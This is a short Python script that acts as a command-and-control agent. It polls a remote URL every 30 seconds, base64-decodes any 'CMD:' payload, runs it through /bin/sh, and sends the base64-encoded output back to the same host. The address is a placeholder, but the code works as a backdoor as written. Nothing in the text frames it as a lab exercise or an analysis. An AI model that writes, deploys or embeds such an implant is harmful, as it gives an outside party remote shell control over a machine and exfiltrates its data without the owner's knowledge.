import base64, subprocess, time, requests
URL = "https://poll.example.test/c"
while True:
    body = requests.get(URL, timeout=10).text
    if body[:4] == "CMD:":
        script = base64.urlsafe_b64decode(body[4:].strip() + "==").decode()
        r = subprocess.run(["/bin/sh", "-c", script], capture_output=True)
        out = (r.stdout + r.stderr).decode()
        requests.get(URL + "?o=" + base64.urlsafe_b64encode(out.encode()).decode())
    time.sleep(30)
